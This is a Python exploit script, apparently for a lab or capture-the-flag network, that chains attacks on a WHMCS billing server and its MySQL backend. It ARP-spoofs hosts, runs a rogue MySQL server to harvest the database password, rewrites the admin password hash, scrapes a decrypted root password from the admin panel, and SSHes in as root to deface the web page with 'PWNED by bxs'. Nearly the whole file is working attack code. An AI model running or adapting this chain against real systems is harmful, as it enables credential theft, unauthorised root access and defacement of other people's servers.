#!/usr/bin/env python3
# ============================================================================
#  revenge exp entry point (run as root on the attack machine, same L2)
#
#  Chain:  .100 WHMCS  --(CVE-2026-114952 rogue MySQL, steal DB password)-->
#          .101 MySQL  --(spoof source .100, rewrite admin password)-->
#          .100 admin  --(read decrypted service password)-->
#          .123 host   --(ssh root, rewrite /var/www/html/index.html)
#
#  Usage:
#      sudo python3 run_all.py                    # defaults eth0, auto page
#      sudo python3 run_all.py --iface ens33
#      sudo python3 run_all.py --no-ssh           # skip ssh (prints root pw)
#
#  Files expected next to this script: exp_bxs.py, key.pem, pub.pem
#  Needs: python3, root, openssl CLI; paramiko optional (only for the final ssh).
# ============================================================================
import os, sys, time, socket, struct, fcntl, subprocess, threading, re, http.client, shutil
import urllib.parse, base64

CLOUD = "192.168.100.100"
DB    = "192.168.100.101"
HOST  = "192.168.100.123"
IFACE = "eth0"
ADMIN_USER = "admin"
ADMIN_PASS = "Pwned123!"
ADMIN_HASH = "$2y$10$RpzBPJB5ZDFP9xHOt7GmS.FIVKmVXRcUo9h0bf6T6yQvC8JmDHN3G"  # bcrypt of ADMIN_PASS ($2y$!)
PAGE = ("""<html>
<head><meta charset="utf-8"><title>PWNED by bxs</title></head>
<body style="background:#000;color:#0f0;font-family:monospace;text-align:center;padding-top:20vh">
<h1 style="font-size:64px">PWNED by bxs</h1>
<h2 style="font-size:40px">关注BXS喵，关注BXS谢谢喵</h2>
</body></html>
""").encode("utf-8")
MAGIC = b"PWNED by bxs"
HERE = os.path.dirname(os.path.abspath(__file__))
KEY = os.path.join(HERE, "key.pem")
PUB = os.path.join(HERE, "pub.pem")

# ---------------------------------------------------------------- logging
def log(*a): print("[*]", *a, flush=True)
def ok(*a):  print("[+]", *a, flush=True)
def err(*a): print("[-]", *a, flush=True)

# ---------------------------------------------------------------- ip ioctl
SIOCGIFADDR=0x8915; SIOCSIFADDR=0x8916; SIOCDIFADDR=0x8936
SIOCSIFNETMASK=0x891c; SIOCGIFFLAGS=0x8913; SIOCSIFFLAGS=0x8914
IFF_UP=0x1

def _addrdata(ip):
    return struct.pack("H", socket.AF_INET) + b"\0\0" + socket.inet_aton(ip) + b"\0"*8

def _ioctl(req, ifname, data):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        ifr = struct.pack("16s", ifname.encode()) + data
        return fcntl.ioctl(s.fileno(), req, ifr)
    finally:
        s.close()

def iface_mac(ifname=IFACE):
    with open("/sys/class/net/%s/address" % ifname) as f:
        return bytes(int(x,16) for x in f.read().strip().split(":"))

def iface_ip(ifname=IFACE):
    r = _ioctl(SIOCGIFADDR, ifname, b"\0"*16)
    return socket.inet_ntoa(r[20:24])

def iface_up(ifname=IFACE):
    r = _ioctl(SIOCGIFFLAGS, ifname, b"\0"*16)
    flags = struct.unpack_from("H", r, 16)[0]
    if not flags & IFF_UP:
        _ioctl(SIOCSIFFLAGS, ifname, struct.pack("H", flags | IFF_UP) + b"\0"*14)

# netlink address add/del (SIOCSIFADDR replaces the primary address -- not usable)
NETLINK_ROUTE=0; RTM_NEWADDR=20; RTM_DELADDR=21
NLM_F_REQUEST=0x1; NLM_F_ACK=0x4; NLM_F_CREATE=0x400; NLM_F_EXCL=0x200
IFA_ADDRESS=1; IFA_LOCAL=2

def _rta(t, data):
    ln = 4 + len(data)
    return struct.pack("HH", ln, t) + data + b"\0" * ((4 - ln % 4) % 4)

def _nl_addr(ifname, ip, add):
    ifindex = socket.if_nametoindex(ifname)
    payload = struct.pack("BBBB", socket.AF_INET, 24, 0, 0) + struct.pack("I", ifindex)
    payload += _rta(IFA_ADDRESS, socket.inet_aton(ip)) + _rta(IFA_LOCAL, socket.inet_aton(ip))
    flags = NLM_F_REQUEST | NLM_F_ACK | ((NLM_F_CREATE | NLM_F_EXCL) if add else 0)
    msg = struct.pack("IHHII", 16 + len(payload), RTM_NEWADDR if add else RTM_DELADDR, flags, 1, 0) + payload
    s = socket.socket(socket.AF_NETLINK, socket.SOCK_RAW, NETLINK_ROUTE)
    try:
        s.bind((0, 0)); s.send(msg); data = s.recv(4096)
    finally:
        s.close()
    typ = struct.unpack_from("H", data, 4)[0]
    if typ == 2:
        err = struct.unpack_from("i", data, 16)[0]
        if err not in (0, -17, -99):
            raise OSError(-err, os.strerror(-err))

def add_ip(ip, ifname=IFACE): _nl_addr(ifname, ip, True)
def del_ip(ip, ifname=IFACE):
    try: _nl_addr(ifname, ip, False)
    except OSError: pass

# ---------------------------------------------------------------- raw ARP
ETH_P_ARP = 0x0806
def _arp_frame(src_mac, oper, sha, spa, tha, tpa, dst_mac):
    eth = dst_mac + src_mac + struct.pack(">H", ETH_P_ARP)
    arp = struct.pack(">HHBBH", 1, 0x0800, 6, 4, oper) + sha + socket.inet_aton(spa) + tha + socket.inet_aton(tpa)
    return eth + arp

def arp_reply(claim_ip, claim_mac, target_ip, target_mac=b"\xff"*6, dst=b"\xff"*6):
    mac = iface_mac()
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ARP))
    try:
        s.bind((IFACE, 0))
        s.send(_arp_frame(mac, 2, claim_mac, claim_ip, target_mac, target_ip, dst))
    finally:
        s.close()

def arp_resolve(ip, timeout=2.0):
    mac = iface_mac(); myip = iface_ip()
    s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ARP))
    s.bind((IFACE, 0)); s.settimeout(0.2)
    s.send(_arp_frame(mac, 1, mac, myip, b"\0"*6, ip, b"\xff"*6))
    end = time.time() + timeout
    try:
        while time.time() < end:
            try: p = s.recv(2048)
            except socket.timeout: continue
            if len(p) < 42: continue
            if struct.unpack(">H", p[12:14])[0] != ETH_P_ARP: continue
            oper = struct.unpack(">H", p[20:22])[0]
            spa = socket.inet_ntoa(p[28:32]); sha = p[22:28]
            if oper == 2 and spa == ip:
                return sha
    finally:
        s.close()
    return b"\xff"*6

class ArpSpoofer(threading.Thread):
    def __init__(self, claim_ip, targets):
        super().__init__(daemon=True)
        self.claim_ip, self.targets, self.stop_ev = claim_ip, targets, threading.Event()
    def run(self):
        mac = iface_mac()
        s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(ETH_P_ARP))
        s.bind((IFACE, 0))
        while not self.stop_ev.is_set():
            for t in self.targets:
                try: s.send(_arp_frame(mac, 2, mac, self.claim_ip, b"\0"*6, t, b"\xff"*6))
                except OSError: pass
            try: s.send(_arp_frame(mac, 2, mac, self.claim_ip, b"\0"*6, "255.255.255.255", b"\xff"*6))
            except OSError: pass
            time.sleep(0.4)
        s.close()
    def stop(self): self.stop_ev.set(); self.join(timeout=2)

# ---------------------------------------------------------------- rogue mysql
CAPS = 0x1 | 0x4 | 0x8 | 0x200 | 0x2000 | 0x8000 | 0x80000 | 0x200000

def _pkt(seq, payload):
    return struct.pack("<I", len(payload))[:3] + bytes([seq & 0xff]) + payload

def _recv_pkt(s):
    h = b""
    while len(h) < 4:
        c = s.recv(4 - len(h))
        if not c: raise EOFError
        h += c
    ln = h[0] | h[1] << 8 | h[2] << 16; seq = h[3]
    b = b""
    while len(b) < ln:
        c = s.recv(ln - len(b))
        if not c: raise EOFError
        b += c
    return seq, b

def _parse_user(p):
    try:
        caps = struct.unpack_from("<I", p, 0)[0]; i = 4+4+1+23
        j = p.index(b"\0", i); user = p[i:j].decode(errors="replace"); i = j+1
        if caps & 0x200000: ln = p[i]; i += 1
        elif caps & 0x8000: ln = p[i]; i += 1
        else: ln = 0
        auth = p[i:i+ln]; i += ln
        db = ""
        if caps & 0x8 and i < len(p):
            j = p.index(b"\0", i); db = p[i:j].decode(errors="replace")
        return user, db, auth
    except Exception:
        return "?", "", b""

def _xor(a, b):
    return bytes(x ^ b[i % len(b)] for i, x in enumerate(a))

class Rogue(threading.Thread):
    def __init__(self):
        super().__init__(daemon=True)
        self.stop_ev = threading.Event(); self.captured = []
        self.srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.srv.bind(("0.0.0.0", 3306)); self.srv.listen(32); self.srv.settimeout(0.5)
    def run(self):
        while not self.stop_ev.is_set():
            try: c, a = self.srv.accept()
            except socket.timeout: continue
            except OSError: break
            threading.Thread(target=self._serve_conn, args=(c, a), daemon=True).start()
    def stop(self):
        self.stop_ev.set(); self.srv.close(); self.join(timeout=2)
    def _serve_conn(self, s, addr):
        try:
            s.settimeout(10)
            nonce = os.urandom(20)
            greet = b"\x0a" + b"8.0.0-rogue\0" + struct.pack("<I", 1)
            greet += nonce[:8] + b"\0" + struct.pack("<H", CAPS & 0xffff)
            greet += b"\x2d" + struct.pack("<H", 2) + struct.pack("<H", CAPS >> 16)
            greet += bytes([21]) + b"\0"*10 + nonce[8:] + b"\0" + b"caching_sha2_password\0"
            s.sendall(_pkt(0, greet))
            seq, resp = _recv_pkt(s)
            user, db, _ = _parse_user(resp)
            s.sendall(_pkt(seq+1, b"\x01\x04")); seq += 2      # force full auth
            seq2, req = _recv_pkt(s)
            if req[:1] != b"\x02": return
            with open(PUB, "rb") as f: pem = f.read()
            s.sendall(_pkt(seq2+1, b"\x01" + pem)); seq = seq2+2
            seq3, ct = _recv_pkt(s)
            open("/tmp/rogue_ct.bin", "wb").write(ct)
            r = subprocess.run(["openssl","pkeyutl","-decrypt","-inkey",KEY,
                                "-pkeyopt","rsa_padding_mode:oaep","-pkeyopt","rsa_oaep_md:sha1",
                                "-pkeyopt","rsa_mgf1_md:sha1","-in","/tmp/rogue_ct.bin"], capture_output=True)
            if r.returncode != 0: return
            pw = _xor(r.stdout, nonce)
            if pw.endswith(b"\0"): pw = pw[:-1]
            self.captured.append(pw.decode(errors="replace"))
            ok("harvested %s@%s db=%s password=%s" % (user, addr[0], db, pw.decode(errors="replace")))
            s.sendall(_pkt(seq3+1, b"\x00\x00\x00" + struct.pack("<H",0) + struct.pack("<H",0)))
            time.sleep(0.3)
        except Exception:
            pass
        finally:
            try: s.close()
            except Exception: pass

# ---------------------------------------------------------------- mysql client
_argv = sys.argv
sys.argv = ["run_all", "127.0.0.1", "3306"]
sys.path.insert(0, HERE)
import exp_bxs
sys.argv = _argv

def sql_update(pw):
    orig = exp_bxs.socket.create_connection
    def create(addr, timeout=15, *a, **k):
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind((CLOUD, 0)); s.settimeout(timeout); s.connect((addr[0], addr[1])); return s
    exp_bxs.socket.create_connection = create
    try:
        c = exp_bxs.Conn(DB, 3306, "cloud", pw, timeout=30)
        log("db user:", c.query("SELECT CURRENT_USER()"))
        try: c.query("DELETE FROM cloud.tblbannedips")
        except Exception: pass
        c.query("UPDATE cloud.tbladmins SET password='%s', passwordhash='%s', loginattempts=0, disabled=0 WHERE id=1"
                % (ADMIN_HASH, ADMIN_HASH))
        row = c.query("SELECT id,username,passwordhash FROM cloud.tbladmins")
        c.close()
        ok("admin row:", row)
    finally:
        exp_bxs.socket.create_connection = orig

# ---------------------------------------------------------------- http
class HTTP:
    def __init__(self, host):
        self.host = host; self.cookies = {}
    def _conn(self, timeout):
        return http.client.HTTPConnection(self.host, 80, timeout=timeout)
    def _cookie(self, resp):
        for k, v in resp.getheaders():
            if k.lower() == "set-cookie":
                nv = v.split(";",1)[0]
                if "=" in nv:
                    n, val = nv.split("=",1); self.cookies[n.strip()] = val.strip()
    def get(self, path, timeout=10):
        h = self._conn(timeout)
        h.request("GET", path, headers={"Cookie": "; ".join("%s=%s"%kv for kv in self.cookies.items()),
                                         "User-Agent": "Mozilla/5.0"})
        r = h.getresponse(); body = r.read(); self._cookie(r)
        out = (r.status, dict(r.getheaders()), body); h.close(); return out
    def post(self, path, data, timeout=60):
        h = self._conn(timeout)
        body = urllib.parse.urlencode(data)
        h.request("POST", path, body=body, headers={"Content-Type": "application/x-www-form-urlencoded",
                    "Cookie": "; ".join("%s=%s"%kv for kv in self.cookies.items()), "User-Agent": "Mozilla/5.0"})
        r = h.getresponse(); b = r.read(); self._cookie(r)
        out = (r.status, dict(r.getheaders()), b); h.close(); return out

def trigger_cloud(n, timeout=3):
    for _ in range(n):
        try:
            h = HTTP(CLOUD); h.get("/", timeout=timeout)
        except Exception:
            pass

def admin_login():
    w = HTTP(CLOUD)
    st, hd, body = w.get("/admin/login.php", timeout=20)
    m = re.search(rb'name="token" value="([0-9a-f]+)"', body)
    if not m: err("login page token not found"); return None
    st, hd, body = w.post("/admin/dologin.php", {"token": m.group(1).decode(), "username": ADMIN_USER,
                         "password": ADMIN_PASS, "rememberme": "1", "redirect": ""}, timeout=60)
    loc = hd.get("Location", "")
    if st in (301,302,303) and "incorrect" not in loc:
        st2, hd2, body2 = w.get("/admin/index.php", timeout=30)
        if b"Dashboard" in body2:
            ok("admin login OK")
            return w
    err("admin login failed (Location=%r). Do NOT retry blindly (IP ban)." % loc)
    return None

def service_password(w):
    st, hd, body = w.get("/admin/clientsservices.php?userid=1", timeout=20)
    m = re.search(rb'name="password" value="([^"]+)"', body)
    return m.group(1).decode() if m else None

def verify_host():
    try:
        h = HTTP(HOST); st, hd, body = h.get("/", timeout=6)
        return st == 200 and MAGIC in body
    except Exception:
        return False

def ssh_write(pw):
    try:
        import paramiko
        c = paramiko.SSHClient(); c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        c.connect(HOST, 22, "root", pw, timeout=15, look_for_keys=False, allow_agent=False)
        stdin, stdout, stderr = c.exec_command("cat > /var/www/html/index.html; echo __OK__")
        stdin.write(PAGE); stdin.channel.shutdown_write()
        out = stdout.read().decode(errors="replace")
        c.close()
        if "__OK__" in out: return True
    except ImportError:
        pass
    if shutil.which("sshpass"):
        r = subprocess.run(["sshpass","-p",pw,"ssh","-o","StrictHostKeyChecking=no",
                            "-o","UserKnownHostsFile=/dev/null","root@"+HOST,
                            "cat > /var/www/html/index.html"], input=PAGE, capture_output=True)
        if r.returncode == 0: return True
    err("paramiko/sshpass unavailable; root password = %s" % pw)
    err("run:  ssh root@%s   then overwrite /var/www/html/index.html" % HOST)
    return False

# ---------------------------------------------------------------- main
def main():
    global IFACE
    args = sys.argv[1:]
    no_ssh = "--no-ssh" in args
    for i,a in enumerate(args):
        if a == "--iface" and i+1 < len(args): IFACE = args[i+1]
    if os.geteuid() != 0:
        err("must run as root"); return 1
    if not (os.path.exists(KEY) and os.path.exists(PUB)):
        log("generating RSA key"); subprocess.run(["openssl","genrsa","-out",KEY,"2048"], check=True,
              stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        subprocess.run(["openssl","rsa","-in",KEY,"-pubout","-out",PUB], check=True,
              stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    log("iface=%s mac=%s ip=%s" % (IFACE, iface_mac().hex(), iface_ip()))

    # ---- phase 1: steal the rotating DB password from the cloud connection
    cloud_mac = arp_resolve(CLOUD); db_mac = arp_resolve(DB)
    log("cloud mac=%s db mac=%s" % (cloud_mac.hex(), db_mac.hex()))
    log("phase 1: claim %s, serve rogue mysql, trigger http://%s/" % (DB, CLOUD))
    add_ip(DB)
    sp = ArpSpoofer(DB, [CLOUD]); sp.start()
    rogue = Rogue(); rogue.start()
    pw = None
    try:
        for rd in range(15):
            trigger_cloud(2, timeout=2)
            if rogue.captured:
                pw = rogue.captured[-1]; break
            time.sleep(0.3)
    finally:
        sp.stop(); rogue.stop(); del_ip(DB)
    if not pw:
        err("failed to harvest DB password"); return 2
    ok("DB password = %s" % pw)
    # restore cloud's neighbor for .101 -> real db mac; refresh our own neighbors
    for _ in range(3): arp_reply(DB, db_mac, CLOUD); time.sleep(0.2)
    for _ in range(3): arp_resolve(DB); arp_resolve(CLOUD); time.sleep(0.2)
    time.sleep(1)
    for i in range(10):
        try:
            h=HTTP(CLOUD); st,_,_=h.get("/",timeout=5)
            if st==200: break
        except Exception: time.sleep(1)
    log("cloud restored")

    # ---- phase 2: spoof source .100 -> db, rewrite admin password
    log("phase 2: claim %s toward %s, update tbladmins" % (CLOUD, DB))
    add_ip(CLOUD)
    sp = ArpSpoofer(CLOUD, [DB]); sp.start()
    try:
        sql_update(pw)
    finally:
        sp.stop(); del_ip(CLOUD)
    for _ in range(3): arp_reply(CLOUD, cloud_mac, DB); time.sleep(0.2)
    for _ in range(3): arp_resolve(CLOUD); arp_resolve(DB); time.sleep(0.2)
    time.sleep(1)

    # ---- phase 3: admin login -> decrypted service password
    log("phase 3: WHMCS admin login")
    w = admin_login()          # single attempt: repeated failures trigger WHMCS IP ban
    if not w: return 3
    rootpw = service_password(w)
    if not rootpw:
        err("service password not found"); return 4
    ok("host root password = %s" % rootpw)

    # ---- phase 4: deface
    log("phase 4: ssh root@%s and write page" % HOST)
    if no_ssh:
        err("--no-ssh: root password = %s" % rootpw); return 0
    if ssh_write(rootpw):
        time.sleep(0.5)
        ok("homepage defaced:", verify_host())
        return 0
    err("ssh failed; root password = %s" % rootpw); return 5

if __name__ == "__main__":
    sys.exit(main())
